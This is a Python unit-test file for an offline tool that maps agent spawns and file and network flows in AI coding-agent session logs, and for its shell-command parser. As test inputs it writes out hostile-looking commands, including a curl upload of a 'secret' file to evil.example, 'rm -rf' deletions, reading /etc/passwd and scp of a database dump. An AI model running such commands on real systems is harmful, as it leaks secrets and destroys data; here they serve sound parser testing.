"""Unit tests for the offline agent-map drawer (evaluation/lineage). Small hand-written sessions where the
right graph is known. Positive and negative cases. No real session data is used."""
from __future__ import annotations

import json
import os

import pytest

from evaluation.lineage import agentmap, quality
from evaluation.lineage.adapters import code_mode_calls, load_session, sniff
from evaluation.lineage.shellparse import is_pathish, looks_like_path, parse_shell, split_commands

CWD = "/w"


# ------------------------------------------------------------------ helpers to write synthetic logs

def _line(**kw):
    kw.setdefault("cwd", CWD)
    return json.dumps(kw)


def use(tid, name, inp, ts):
    return _line(type="assistant", timestamp=ts,
                 message={"role": "assistant", "content": [{"type": "tool_use", "id": tid, "name": name, "input": inp}]})


def result(tid, text, ts, tur=None, is_error=False):
    rec = dict(type="user", timestamp=ts,
               message={"role": "user", "content": [{"type": "tool_result", "tool_use_id": tid, "content": text,
                                                     "is_error": is_error}]})
    if tur is not None:
        rec["toolUseResult"] = tur
    return _line(**rec)


def write_session(tmp_path, main_lines, subagents=None, name="s1"):
    main = tmp_path / f"{name}.jsonl"
    main.write_text("\n".join(main_lines) + "\n")
    for aid, (lines, meta) in (subagents or {}).items():
        d = tmp_path / name / "subagents"
        d.mkdir(parents=True, exist_ok=True)
        (d / f"agent-{aid}.jsonl").write_text("\n".join(lines) + "\n")
        if meta is not None:
            (d / f"agent-{aid}.meta.json").write_text(json.dumps(meta))
    return str(main)


def graph(path, **kw):
    sess, g, stats, checks, other = agentmap.build(path, **kw)
    return sess, g, stats


def edges(g, kind=None):
    return {(e["src"], e["dst"], e["kind"], e["basis"]) for e in g.edges.values() if kind is None or e["kind"] == kind}


def shell_paths(cmd, kind, cwd=CWD):
    return sorted(p for p, _ in getattr(parse_shell(cmd, cwd), kind))


# ------------------------------------------------------------------ the core scenario: A spawns B, B writes X, C reads X

@pytest.fixture
def three_agents(tmp_path):
    main = [
        use("t1", "Agent", {"prompt": "write /w/out/x.csv", "subagent_type": "writer", "description": "B"}, "2026-01-01T00:00:01Z"),
        result("t1", "done, wrote /w/out/x.csv", "2026-01-01T00:00:05Z", tur={"agentId": "bbb", "status": "completed"}),
        use("t2", "Agent", {"prompt": "read the csv", "subagent_type": "reader", "description": "C"}, "2026-01-01T00:00:06Z"),
        result("t2", "ok", "2026-01-01T00:00:09Z", tur={"agentId": "ccc", "status": "completed"}),
    ]
    b = [use("b1", "Write", {"file_path": "/w/out/x.csv", "content": "a,b\n1,2\n"}, "2026-01-01T00:00:03Z"),
         result("b1", "written", "2026-01-01T00:00:03Z")]
    c = [use("c1", "Read", {"file_path": "/w/out/x.csv"}, "2026-01-01T00:00:07Z"),
         result("c1", "a,b\n1,2\n", "2026-01-01T00:00:07Z",
                tur={"type": "text", "file": {"filePath": "/w/out/x.csv", "content": "a,b\n1,2\n"}})]
    return write_session(tmp_path, main, {"bbb": (b, {"toolUseId": "t1", "agentType": "writer"}),
                                          "ccc": (c, None)})


def test_spawn_write_read_flow(three_agents):
    sess, g, st = graph(three_agents)
    e = edges(g)
    assert ("agent:main", "agent:bbb", "spawned", "log-field") in e
    assert ("agent:main", "agent:ccc", "spawned", "log-field") in e
    assert ("agent:bbb", "file:/w/out/x.csv", "wrote", "log-field") in e
    assert ("file:/w/out/x.csv", "agent:ccc", "read", "log-field") in e
    assert ("agent:bbb", "agent:ccc", "flow-via-file", "path-match") in e
    assert ("agent:bbb", "agent:ccc", "same-content", "content-hash") in e
    assert ("agent:bbb", "agent:main", "reported", "log-field") in e
    assert ("agent:bbb", "file:/w/out/x.csv", "named-in-report", "text-mention") in e
    assert ("file:/w/out/x.csv", "agent:bbb", "named-in-prompt", "text-mention") in e
    assert st["spawn_calls"] == 2 and st["spawn_calls_with_child_trace"] == 2
    assert st.get("orphan_subagent_traces", 0) == 0


def test_no_flow_when_reader_comes_first(tmp_path):
    main = [use("t1", "Agent", {"prompt": "p"}, "2026-01-01T00:00:01Z"),
            result("t1", "ok", "2026-01-01T00:00:02Z", tur={"agentId": "bbb"}),
            use("m1", "Read", {"file_path": "/w/x"}, "2026-01-01T00:00:00Z")]
    b = [use("b1", "Write", {"file_path": "/w/x", "content": "z"}, "2026-01-01T00:00:01.5Z")]
    p = write_session(tmp_path, main, {"bbb": (b, None)})
    _, g, _ = graph(p)
    assert not edges(g, "flow-via-file")  # main read BEFORE b wrote: no data moved


def test_orphan_subagent_file_is_counted(tmp_path):
    p = write_session(tmp_path, [use("m1", "Read", {"file_path": "/w/a.txt"}, "2026-01-01T00:00:00Z")],
                      {"zzz": ([use("z1", "Read", {"file_path": "/w/b.txt"}, "2026-01-01T00:00:01Z")], None)})
    _, g, st = graph(p)
    assert st["orphan_subagent_traces"] == 1
    assert not edges(g, "spawned")


def test_meta_json_link_when_result_has_no_agent_id(tmp_path):
    main = [use("t1", "Task", {"prompt": "p", "subagent_type": "x"}, "2026-01-01T00:00:01Z"),
            result("t1", "ok", "2026-01-01T00:00:02Z", tur={"status": "completed"})]
    p = write_session(tmp_path, main, {"kid": ([use("k1", "Read", {"file_path": "/w/a"}, "2026-01-01T00:00:01Z")],
                                               {"toolUseId": "t1"})})
    _, g, st = graph(p)
    assert ("agent:main", "agent:kid", "spawned", "log-field") in edges(g)
    assert st["spawn_calls_with_child_id"] == 1


def test_spawn_without_result_is_unlinked(tmp_path):
    p = write_session(tmp_path, [use("t1", "Agent", {"prompt": "p"}, "2026-01-01T00:00:01Z")])
    _, g, st = graph(p)
    assert st["spawn_calls_without_child_id"] == 1 and st["spawn_calls_without_child_id_no_result"] == 1


def test_async_report_via_task_notification(tmp_path):
    main = [use("t1", "Agent", {"prompt": "p", "run_in_background": True}, "2026-01-01T00:00:01Z"),
            result("t1", "launched", "2026-01-01T00:00:02Z", tur={"agentId": "abc123", "isAsync": True}),
            _line(type="user", timestamp="2026-01-01T00:00:09Z",
                  message={"role": "user", "content": "<task-notification><task-id>abc123</task-id>"
                                                      "<result>finished /w/r.md</result></task-notification>"})]
    b = [use("b1", "Write", {"file_path": "/w/r.md", "content": "r"}, "2026-01-01T00:00:03Z")]
    p = write_session(tmp_path, main, {"abc123": (b, None)})
    _, g, st = graph(p)
    rep = [e for e in g.edges.values() if e["kind"] == "reported"]
    assert len(rep) == 1 and rep[0]["detail"] == "task-notification"
    assert ("agent:abc123", "file:/w/r.md", "named-in-report", "text-mention") in edges(g)
    assert st.get("async_without_notification", 0) == 0


def test_async_without_notification_is_counted(tmp_path):
    main = [use("t1", "Agent", {"prompt": "p", "run_in_background": True}, "2026-01-01T00:00:01Z"),
            result("t1", "launched", "2026-01-01T00:00:02Z", tur={"agentId": "abc123", "isAsync": True})]
    p = write_session(tmp_path, main, {"abc123": ([use("b1", "Read", {"file_path": "/w/a"}, "2026-01-01T00:00:03Z")], None)})
    _, g, st = graph(p)
    assert st["async_without_notification"] == 1
    assert not edges(g, "reported")


def test_duplicate_tool_use_from_resume_is_ignored(tmp_path):
    line = use("t9", "Write", {"file_path": "/w/a.txt", "content": "x"}, "2026-01-01T00:00:01Z")
    p = write_session(tmp_path, [line, result("t9", "ok", "2026-01-01T00:00:02Z"), line,
                                 result("t9", "ok", "2026-01-01T00:00:02Z")])
    _, g, st = graph(p)
    assert st["duplicate_tool_use_copies_skipped"] == 1
    assert st["tool_calls"] == 1
    assert [e["count"] for e in g.edges.values() if e["kind"] == "wrote"] == [1]


def test_distinct_ids_are_not_deduplicated(tmp_path):
    p = write_session(tmp_path, [use("a1", "Read", {"file_path": "/w/a"}, "t1"), use("a2", "Read", {"file_path": "/w/a"}, "t2")])
    _, _, st = graph(p)
    assert st["tool_calls"] == 2 and st.get("duplicate_tool_use_copies_skipped", 0) == 0


def test_inline_progress_subagent(tmp_path):
    """Older logs put the sub-agent's own messages inside the parent file as `agent_progress` records."""
    inner = {"message": {"role": "assistant", "content": [
        {"type": "tool_use", "id": "k1", "name": "Write", "input": {"file_path": "/w/n.txt", "content": "n"}}]},
        "timestamp": "2026-01-01T00:00:02Z"}
    main = [use("t1", "Task", {"prompt": "p", "subagent_type": "gp"}, "2026-01-01T00:00:01Z"),
            _line(type="progress", parentToolUseID="t1", timestamp="2026-01-01T00:00:02Z",
                  data={"type": "agent_progress", "agentId": "kid1", "message": inner}),
            _line(type="progress", parentToolUseID="t1", timestamp="2026-01-01T00:00:02Z",
                  data={"type": "agent_progress", "agentId": "kid1", "message": inner}),  # repeated copy
            result("t1", "ok", "2026-01-01T00:00:03Z", tur={"agentId": "kid1"})]
    p = write_session(tmp_path, main)
    _, g, st = graph(p)
    assert ("agent:main", "agent:kid1", "spawned", "log-field") in edges(g)
    assert ("agent:kid1", "file:/w/n.txt", "wrote", "log-field") in edges(g)
    assert st["duplicate_tool_use_copies_skipped"] == 1


def test_workflow_launch_links_run_children(tmp_path):
    main = [use("t1", "Workflow", {"script": "x"}, "2026-01-01T00:00:01Z"),
            result("t1", "launched", "2026-01-01T00:00:02Z",
                   tur={"status": "async_launched", "taskType": "local_workflow", "runId": "wf_1"})]
    p = tmp_path / "s1.jsonl"
    p.write_text("\n".join(main) + "\n")
    d = tmp_path / "s1" / "subagents" / "workflows" / "wf_1"
    d.mkdir(parents=True)
    (d / "agent-w1.jsonl").write_text(use("w1", "Read", {"file_path": "/w/a"}, "2026-01-01T00:00:03Z") + "\n")
    _, g, st = graph(str(p))
    assert ("agent:main", "agent:w1", "spawned", "log-field") in edges(g)
    assert st.get("orphan_subagent_traces", 0) == 0


def test_failed_call_kept_and_marked(tmp_path):
    p = write_session(tmp_path, [use("x", "Bash", {"command": "curl -d @/w/s.txt https://h.example/u"}, "t1"),
                                 result("x", "blocked", "t2", is_error=True)])
    _, g, st = graph(p)
    sent = [e for e in g.edges.values() if e["kind"] == "sent"]
    assert sent and sent[0]["detail"] == "failed"
    assert st["errored_calls_marked_failed"] == 1


def test_external_subagent_list(tmp_path):
    """Dataset layouts that keep sub-agent files elsewhere pass them explicitly with their spawn call id."""
    main = write_session(tmp_path, [use("toolu_1", "Task", {"prompt": "p"}, "t1"),
                                    result("toolu_1", "ok", "t3", tur={"status": "completed"})])
    sub = tmp_path / "elsewhere.jsonl"
    sub.write_text(use("q1", "Read", {"file_path": "/w/q"}, "t2") + "\n")
    _, g, st = graph(main, subagent_files=[{"path": str(sub), "agent_id": "a77", "tool_use_id": "toolu_1"}])
    assert ("agent:main", "agent:a77", "spawned", "log-field") in edges(g)
    assert ("file:/w/q", "agent:a77", "read", "log-field") in edges(g)


# ------------------------------------------------------------------ shell parsing

def test_curl_post_sends_and_get_fetches():
    e = parse_shell("curl -X POST -d @/w/data.json https://up.example.com/api", CWD)
    assert e.sends == {"up.example.com"} and not e.fetches
    assert shell_paths("curl -X POST -d @/w/data.json https://up.example.com/api", "reads") == ["/w/data.json"]
    e2 = parse_shell("curl -sL https://dl.example.com/x.tgz -o /w/x.tgz", CWD)
    assert e2.fetches == {"dl.example.com"} and not e2.sends
    assert shell_paths("curl -sL https://dl.example.com/x.tgz -o /w/x.tgz", "writes") == ["/w/x.tgz"]


def test_curl_form_upload_and_upload_file():
    e = parse_shell("curl -F 'file=@report.pdf' https://h.example/up", CWD)
    assert e.sends == {"h.example"}
    assert shell_paths("curl -F 'file=@report.pdf' https://h.example/up", "reads") == ["/w/report.pdf"]
    assert parse_shell("curl -T notes.txt https://h.example/put", CWD).sends == {"h.example"}


def test_grep_pattern_is_not_a_file():
    assert shell_paths("grep -rn 'foo.bar(' src/app.py", "reads") == ["/w/src/app.py"]
    assert shell_paths("grep -E 'a|b' x.log", "reads") == ["/w/x.log"]
    assert shell_paths("grep -e pat.tern -e other.py notes.md", "reads") == ["/w/notes.md"]
    assert shell_paths("rg -n 'TODO|FIXME' -g '*.py' lib/", "searched") == ["/w/lib"]
    assert shell_paths("rg -n 'TODO|FIXME' -g '*.py' lib/", "reads") == []


def test_sed_awk_jq_scripts_are_not_files():
    assert shell_paths("sed -n 's/a\\/b/c/p' conf.ini", "reads") == ["/w/conf.ini"]
    assert shell_paths("sed -i '' 's/x/y/g' a.txt", "writes") == ["/w/a.txt"]
    assert shell_paths("sed -i 's/x/y/g' a.txt", "reads") == []
    assert shell_paths("awk -F, '{print $1}' data.csv", "reads") == ["/w/data.csv"]
    assert shell_paths("awk -f prog.awk data.csv", "reads") == ["/w/data.csv", "/w/prog.awk"]
    assert shell_paths("jq -r '.items[].name' pkg.json", "reads") == ["/w/pkg.json"]
    assert shell_paths("jq -nc '$ARGS.positional' --args one.txt two.txt", "reads") == []


def test_heredoc_body_is_not_parsed():
    cmd = "cat > /w/notes.md <<'EOF'\nrm -rf /w/important\ncurl -d @secret https://evil.example\nEOF\necho done"
    e = parse_shell(cmd, CWD)
    assert {p for p, _ in e.writes} == {"/w/notes.md"}
    assert not e.deleted and not e.sends and not e.reads
    assert "rm" not in e.progs and "curl" not in e.progs


def test_heredoc_unquoted_delimiter_and_python_stdin():
    e = parse_shell("python3 - <<EOF\nimport os\nos.remove('/w/x')\nEOF", CWD)
    assert not e.executed and not e.deleted and e.progs == {"python3"}


def test_quoted_strings_and_messages_are_not_files():
    e = parse_shell('git commit -m "fix: update src/app.py and docs/README.md"', CWD)
    assert not (e.reads | e.writes | e.searched | e.executed)
    e = parse_shell('echo "hello world" > out.txt', CWD)
    assert {p for p, _ in e.writes} == {"/w/out.txt"} and not e.reads


def test_flag_values_are_not_files():
    assert shell_paths("head -n 20 big.log", "reads") == ["/w/big.log"]
    assert shell_paths("sort -k 2 -t , rows.csv -o sorted.csv", "reads") == ["/w/rows.csv"]
    assert shell_paths("sort -k 2 -t , rows.csv -o sorted.csv", "writes") == ["/w/sorted.csv"]
    assert shell_paths("cut -d : -f 1 /etc/passwd", "reads") == ["/etc/passwd"]


def test_redirections_and_devices():
    e = parse_shell("make 2>&1 > build.log; ls nope 2>/dev/null; wc -l < in.txt", CWD)
    assert {p for p, _ in e.writes} == {"/w/build.log"}
    assert {p for p, _ in e.reads} == {"/w/in.txt"}


def test_cd_changes_resolution_and_unknown_cd_stops_it():
    assert shell_paths("cd sub && cat a.txt", "reads") == ["/w/sub/a.txt"]
    e = parse_shell('cd "$DIR" && cat a.txt', CWD)
    assert [p for p, _ in e.reads] == ["a.txt"]  # cwd unknown: left relative, never guessed


def test_interpreters_scripts_and_subcommands():
    assert shell_paths("python3 -u tools/run.py --out x.json", "executed") == ["/w/tools/run.py"]
    assert shell_paths("python3 -c 'print(1)'", "executed") == []
    assert shell_paths("python -m pytest tests/", "executed") == []
    assert shell_paths("bun install", "executed") == []
    assert shell_paths("bun run lint:fix", "executed") == []
    assert shell_paths("./scripts/deploy.sh prod", "executed") == ["/w/scripts/deploy.sh"]
    assert shell_paths("bash -c 'cat inner.txt'", "reads") == ["/w/inner.txt"]


def test_command_v_runs_nothing():
    e = parse_shell("command -v node npx python3", CWD)
    assert not e.executed and not e.progs


def test_find_expression_words_are_not_paths():
    assert shell_paths("find src -maxdepth 2 -name '*.py' -type f", "searched") == ["/w/src"]


def test_globs_and_variables_are_skipped():
    e = parse_shell("rm -rf build/* $OUT/tmp", CWD)
    assert not e.deleted
    assert e.skipped.get("glob") == 1 and e.skipped.get("dynamic") == 1


def test_cp_mv_scp_directions():
    assert shell_paths("cp a.txt b.txt", "reads") == ["/w/a.txt"]
    assert shell_paths("cp a.txt b.txt", "writes") == ["/w/b.txt"]
    e = parse_shell("scp ./dump.sql user@backup.example.com:/srv/", CWD)
    assert e.sends == {"backup.example.com"}
    e = parse_shell("scp user@db.example.com:/tmp/x ./x", CWD)
    assert e.fetches == {"db.example.com"} and not e.sends


def test_arithmetic_is_not_a_command():
    e = parse_shell("i=$((i+1)); echo $i", CWD)
    assert e.progs == {"echo"}


def test_fallback_keeps_multiline_quotes_together():
    # the first line is not valid shell, so the text is read in pieces: a quoted message that runs over
    # several lines must stay one piece and must not be read as commands
    cmd = 'echo )( broken\ngit commit -m "first line\nrm -rf everything\nlast"'
    e = parse_shell(cmd, CWD)
    assert e.parser != "reader" and "git" in e.progs
    assert "rm" not in e.progs and not e.deleted


def test_split_commands_uses_the_reader_when_possible():
    cmds, how = split_commands("ls -la && cat x.txt | grep y")
    assert how == "reader" and [c.words[0].text for c in cmds] == ["ls", "cat", "grep"]


def test_path_shape_tests():
    assert is_pathish("src/app.py") and is_pathish("Makefile")
    for w in ("a|b", "$HOME/x", "*.py", "-rf", "12", "https://x.y/z", "two words", ""):
        assert not is_pathish(w)
    assert looks_like_path("src/app.py") and looks_like_path(".env") and looks_like_path("Dockerfile")
    assert not looks_like_path("pattern") and not looks_like_path("s/a/b/g")
    assert looks_like_path("/Users/x/Library/Application Support/a.json")
    assert not looks_like_path("/Users/x/Library/Application Support/a.json", strict=True)
    assert looks_like_path("C:\\proj\\src\\main.rs") and not looks_like_path("/a/$x")


# ------------------------------------------------------------------ other formats

def _jl(path, recs):
    path.write_text("\n".join(json.dumps(r) for r in recs) + "\n")
    return str(path)


def test_codex_format(tmp_path):
    p = _jl(tmp_path / "rollout.jsonl", [
        {"type": "session_meta", "timestamp": "t0", "payload": {"cwd": "/repo", "id": "x"}},
        {"type": "response_item", "timestamp": "t1", "payload": {"type": "function_call", "name": "shell_command",
                                                                 "call_id": "c1", "arguments": json.dumps({"command": "cat README.md", "workdir": "/repo"})}},
        {"type": "response_item", "timestamp": "t2", "payload": {"type": "function_call_output", "call_id": "c1", "output": "hi"}},
        {"type": "response_item", "timestamp": "t3", "payload": {"type": "custom_tool_call", "name": "apply_patch", "call_id": "c2",
                                                                 "input": "*** Begin Patch\n*** Add File: new.py\n+x\n*** Update File: old.py\n@@\n-a\n+b\n*** End Patch"}},
        {"type": "response_item", "timestamp": "t4", "payload": {"type": "function_call", "name": "spawn_agent", "call_id": "c3",
                                                                 "arguments": json.dumps({"message": "go", "agent_type": "worker"})}},
        {"type": "response_item", "timestamp": "t5", "payload": {"type": "function_call_output", "call_id": "c3", "output": json.dumps({"agent_id": "th-9", "nickname": "n"})}},
        {"type": "response_item", "timestamp": "t6", "payload": {"type": "custom_tool_call", "name": "exec", "call_id": "c4",
                                                                 "input": 'const r = await tools.exec_command({cmd: "rm -f stale.log", workdir: "/repo"});'}},
    ])
    assert sniff(p) == "codex"
    sess, g, st = graph(p)
    e = edges(g)
    assert ("file:/repo/README.md", "agent:main", "read", "shell-parse") in e
    assert ("agent:main", "file:/repo/new.py", "wrote", "log-field") in e
    assert ("agent:main", "file:/repo/old.py", "edited", "log-field") in e
    assert ("agent:main", "agent:th-9", "spawned", "log-field") in e
    assert ("agent:main", "file:/repo/stale.log", "deleted", "shell-parse") in e
    assert st["spawn_calls_child_trace_absent"] == 1


def test_code_mode_template_literal_is_not_trusted():
    assert code_mode_calls('tools.exec_command({cmd: `rm ${x}`})') == [("exec_command", {})]
    assert code_mode_calls("tools.shell_command({command: 'ls -la', workdir: '/r'})") == [
        ("shell_command", {"command": "ls -la", "workdir": "/r"})]


def test_copilot_inline_subagents(tmp_path):
    p = _jl(tmp_path / "events.jsonl", [
        {"type": "session.start", "id": "1", "timestamp": "t0", "data": {"context": {"cwd": "/r"}}},
        {"type": "tool.execution_start", "id": "2", "timestamp": "t1", "data": {"toolCallId": "T1", "toolName": "task",
                                                                               "arguments": {"prompt": "p", "agent_type": "explore"}}},
        {"type": "tool.execution_start", "id": "3", "timestamp": "t2", "agentId": "sub1",
         "data": {"toolCallId": "T2", "toolName": "view", "parentToolCallId": "T1", "arguments": {"path": "/r/a.md"}}},
        {"type": "tool.execution_complete", "id": "4", "timestamp": "t3", "data": {"toolCallId": "T1", "success": True, "result": {"content": "ok"}}},
    ])
    assert sniff(p) == "copilot"
    _, g, st = graph(p)
    assert ("agent:main", "agent:sub1", "spawned", "log-field") in edges(g)
    assert ("file:/r/a.md", "agent:sub1", "read", "log-field") in edges(g)


def test_pi_format(tmp_path):
    p = _jl(tmp_path / "pi.jsonl", [
        {"type": "session", "id": "s", "cwd": "/p", "timestamp": "t0", "version": 3},
        {"type": "message", "id": "m1", "timestamp": "t1", "message": {"role": "assistant", "content": [
            {"type": "toolCall", "id": "k1", "name": "write", "arguments": {"path": "o.txt", "content": "x"}}]}},
        {"type": "message", "id": "m2", "timestamp": "t2", "message": {"role": "toolResult", "toolCallId": "k1",
                                                                       "isError": False, "content": [{"type": "text", "text": "ok"}]}},
    ])
    assert sniff(p) == "pi"
    _, g, _ = graph(p)
    assert ("agent:main", "file:/p/o.txt", "wrote", "log-field") in edges(g)


def test_opencode_document(tmp_path):
    doc = {"info": {"directory": "/oc", "id": "ses_1"}, "messages": [{"info": {"role": "assistant"}, "parts": [
        {"type": "tool", "callID": "c1", "tool": "read", "state": {"input": {"filePath": "/oc/a.ts"}, "status": "completed",
                                                                   "time": {"start": 1, "end": 2}, "output": "x"}},
        {"type": "tool", "callID": "c2", "tool": "task", "state": {"input": {"prompt": "p", "subagent_type": "general"},
                                                                   "status": "completed", "time": {"start": 3}, "metadata": {"sessionId": "ses_2"}}}]}]}
    p = tmp_path / "oc.json"
    p.write_text(json.dumps(doc))
    assert sniff(str(p)) == "opencode"
    _, g, _ = graph(str(p))
    assert ("file:/oc/a.ts", "agent:main", "read", "log-field") in edges(g)
    assert ("agent:main", "agent:ses_2", "spawned", "log-field") in edges(g)


def test_unknown_format_is_counted_not_crashing(tmp_path):
    p = _jl(tmp_path / "x.jsonl", [{"foo": 1}, {"bar": 2}])
    sess, g, st = graph(p)
    assert sess.format == "unknown" and st["unsupported_format"] == 1


def test_bad_json_lines_are_counted(tmp_path):
    p = tmp_path / "s.jsonl"
    p.write_text(use("a", "Read", {"file_path": "/w/a"}, "t") + "\n{not json\n")
    _, _, st = graph(str(p))
    assert st["parse_failures_json_line"] == 1 and st["tool_calls"] == 1


# ------------------------------------------------------------------ outputs and the quality runner

def test_outputs_are_deterministic(three_agents, tmp_path):
    texts = []
    for _ in range(2):
        sess, g, st, ch, ot = agentmap.build(three_agents)
        texts.append(agentmap.render(sess, g, st, ch, ot)[1])
    assert texts[0] == texts[1]
    assert set(texts[0]) == {"graph.json", "graph.dot", "graph.mmd", "graph.html"}
    assert "<svg" in texts[0]["graph.html"] and texts[0]["graph.mmd"].startswith("flowchart LR")


def test_quality_runner_report(three_agents, tmp_path):
    out = tmp_path / "run"
    rep = quality.run([{"name": "s1", "main": three_agents, "group": "g"}], str(out), draw="multi")
    a = rep["all"]
    assert a["sessions_ok"] == 1 and a["deterministic"] == 1 and a["crashes"] == 0
    assert a["spawn_link_pct"] == 100.0 and a["orphan_subagent_traces"] == 0
    assert a["junk_shape"] == 0
    assert os.path.isfile(out / "report.json") and os.path.isfile(out / "drawings" / "s1" / "graph.html")


def test_orphan_named_in_notification_gets_report_edge(tmp_path):
    """Spawn call made before a resume is missing; a task-notification naming the child still links the report."""
    main = [_line(type="queue-operation", operation="enqueue", timestamp="t5",
                  content="<task-notification><tool-use-id>toolu_old</tool-use-id>done</task-notification>")]
    p = write_session(tmp_path, main, {"kid": ([use("k1", "Read", {"file_path": "/w/a"}, "t1")], {"toolUseId": "toolu_old"})})
    _, g, st = graph(p)
    assert st["orphan_subagent_traces"] == 1 and st["orphan_reported_via_notification"] == 1
    assert ("agent:kid", "agent:main", "reported", "log-field") in edges(g)
    assert not edges(g, "spawned")


def test_orphan_not_named_anywhere_gets_no_edge(tmp_path):
    p = write_session(tmp_path, [_line(type="queue-operation", operation="enqueue", timestamp="t5",
                                       content="<task-notification>other</task-notification>")],
                      {"kid": ([use("k1", "Read", {"file_path": "/w/a"}, "t1")], {"toolUseId": "toolu_old"})})
    _, g, st = graph(p)
    assert st.get("orphan_reported_via_notification", 0) == 0 and not edges(g, "reported")


# ------------------------------------------------------------------ the shell reader's structure (Mapper clean-up)
# Each test is one general rule: what a word IS in the syntax tree decides whether it can be drawn.

def progs(cmd):
    e = parse_shell(cmd, CWD)
    return e.parser, e.progs


def test_no_old_reader_import_under_lineage():
    import evaluation.lineage as pkg
    old = "bash" + "lex"
    folder = os.path.dirname(pkg.__file__)
    for name in sorted(os.listdir(folder)):
        if name.endswith(".py"):
            with open(os.path.join(folder, name), encoding="utf-8") as fh:
                assert old not in fh.read(), name


def test_loop_words_and_loop_items_are_not_commands_or_files():
    how, p = progs('for f in a.txt b.txt; do cat "$f"; done')
    assert how == "reader" and p == {"cat"}
    e = parse_shell("for f in a.txt b.txt; do echo hi; done", CWD)
    assert not (e.reads | e.writes | e.searched | e.executed | e.deleted)
    how, p = progs("while read -r line; do echo x; done; until false; do break; done")
    assert how == "reader" and p == {"read", "echo", "false", "break"}
    how, p = progs("if grep -q x f.txt; then echo yes; elif true; then echo maybe; else echo no; fi")
    assert how == "reader" and p == {"grep", "echo", "true"}
    how, p = progs("! grep -q x f.txt && { echo a; }")
    assert how == "reader" and p == {"grep", "echo"}


def test_a_substitution_in_a_loop_header_is_still_a_command():
    e = parse_shell("for f in $(ls src/); do wc -l notes.txt; done", CWD)
    assert e.progs == {"ls", "wc"} and shell_paths("for f in $(ls src/); do :; done", "searched") == ["/w/src"]


def test_case_patterns_are_not_commands_or_files_but_bodies_are():
    cmd = 'case "$x" in\n  a.txt|b.txt) cat real.txt ;;\n  *.md) rm old.md; echo done ;;\n  *) ;;\nesac'
    e = parse_shell(cmd, CWD)
    assert e.parser == "reader" and e.progs == {"cat", "rm", "echo"}
    assert sorted(p for p, _ in e.reads) == ["/w/real.txt"] and sorted(p for p, _ in e.deleted) == ["/w/old.md"]
    e = parse_shell("case $(uname -s) in Darwin) echo mac ;; esac", CWD)
    assert e.progs == {"uname", "echo"}


def test_select_and_arithmetic_for_loops():
    how, p = progs("select x in one two; do echo $x; break; done")
    assert how == "reader" and p == {"echo", "break"}
    how, p = progs("for ((i=0; i<3; i++)); do touch out.log; done")
    assert how == "reader" and p == {"touch"}


def test_conditions_and_arithmetic_run_no_program():
    how, p = progs("if [[ -f a.txt && $x == y* ]]; then echo hi; fi")
    assert how == "reader" and p == {"echo"}
    how, p = progs("(( count++ )); echo $(( count + 1 ))")
    assert how == "reader" and p == {"echo"}
    e = parse_shell('[[ -n "$(cat state.txt)" ]] && echo $(( $(wc -l < n.txt) + 1 ))', CWD)
    assert e.progs == {"cat", "echo", "wc"}
    assert sorted(p for p, _ in e.reads) == ["/w/n.txt", "/w/state.txt"]


def test_array_assignment_is_not_a_command():
    how, p = progs('files=(a.txt b.txt $(ls d)); local q=(1 2); cat "${files[@]}"')
    assert how == "reader" and p == {"ls", "local", "cat"}
    assert not parse_shell("files=(a.txt b.txt)", CWD).reads


def test_time_is_a_reserved_word_in_front_of_a_command_or_group():
    e = parse_shell("time ls src/app.py", CWD)
    assert e.parser == "reader" and e.progs == {"ls"}
    assert parse_shell("time -p ls src/app.py", CWD).progs == {"ls"}
    e = parse_shell('time (head ids.txt | while read h; do curl -sS "https://files.example.org/$h"; done) > t.log', CWD)
    assert e.parser == "reader" and e.progs == {"head", "read", "curl"}
    assert e.fetches == {"files.example.org"}
    assert sorted(p for p, _ in e.reads) == ["/w/ids.txt"] and sorted(p for p, _ in e.writes) == ["/w/t.log"]


def test_here_document_body_is_text_even_inside_a_substitution():
    tick = "`"
    cmd = ('git commit -m "$(cat <<\'EOF\'\nfix: use ' + tick + "rm" + tick + " and " + tick + "/api/v1" + tick
           + "\n\nkey: value\nEOF\n)\"\necho after")
    e = parse_shell(cmd, CWD)
    assert e.parser == "reader" and e.progs == {"git", "cat", "echo"}
    assert not (e.reads | e.writes | e.executed | e.deleted)
    cmd = "for i in 1 2; do\npython3 - <<'PY'\nimport os\nprint(os.getcwd())\nPY\ndone"
    e = parse_shell(cmd, CWD)
    assert e.parser == "reader" and e.progs == {"python3"}


def test_shell_function_definition_and_call():
    e = parse_shell('mk() { mkdir -p "$1"; }\nmk out\nmk https://files.example.org/x other', CWD)
    assert e.parser == "reader" and e.progs == {"mkdir"}
    assert e.skipped.get("shell_function") == 2
    assert e.fetches == {"files.example.org"}          # a URL handed to the function is still drawn
    e = parse_shell("function build { make all; }; build", CWD)
    assert e.progs == {"make"}
    assert parse_shell("build", CWD).progs == {"build"}  # not defined in this text: an ordinary program


def test_redirect_on_a_whole_construct_is_drawn():
    assert shell_paths('while read -r l; do echo "$l"; done < list.txt', "reads") == ["/w/list.txt"]
    assert shell_paths("{ echo a; echo b; } > out.txt", "writes") == ["/w/out.txt"]
    assert shell_paths("for i in 1 2; do echo $i; done >> log.txt 2>&1", "writes") == ["/w/log.txt"]


def test_assignment_prefix_with_quotes_is_not_a_program():
    e = parse_shell('NAME="tool.cjs"; ROOT="$(pwd)"; A=1 B="two words" node run.js', CWD)
    assert e.parser == "reader" and e.progs == {"pwd", "node"}
    assert sorted(p for p, _ in e.executed) == ["/w/run.js"]


def test_reserved_words_stay_out_on_the_tokenizer_path():
    # an unbalanced parenthesis: the reader has no tree, the pieces go to the tokenizer
    e = parse_shell("for f in a b; do cat x.txt )( ; done", CWD)
    assert e.parser != "reader"
    assert not ({"for", "do", "done", "in"} & e.progs)


def test_quoted_first_word_in_text_that_is_not_shell_is_not_a_program():
    # a list literal of another language: the text as a whole has no shell tree
    cmd = "$files = @(\n'src/app/actions.ts',\n'src/app/page.tsx'\n)\nGet-Content $files[0]"
    e = parse_shell(cmd, CWD)
    assert e.parser != "reader" and e.skipped.get("recovered_quoted_name") == 2
    assert not any(p.endswith((".ts", ".tsx", ".ts,", ".tsx,")) for p in e.progs)
    # in valid shell a quoted program name is still a program
    assert parse_shell("'/opt/my tools/run' --fast; \"mytool\" x", CWD).progs == {"run", "mytool"}


def test_nested_shell_code_with_a_spliced_variable_is_still_read():
    cmd = "bash -c 'grep -c x notes.txt; curl -s -o '\"$OUT\"'/r.json https://api.example.org/v1'"
    e = parse_shell(cmd, CWD)
    assert e.progs == {"bash", "grep", "curl"} and e.fetches == {"api.example.org"}
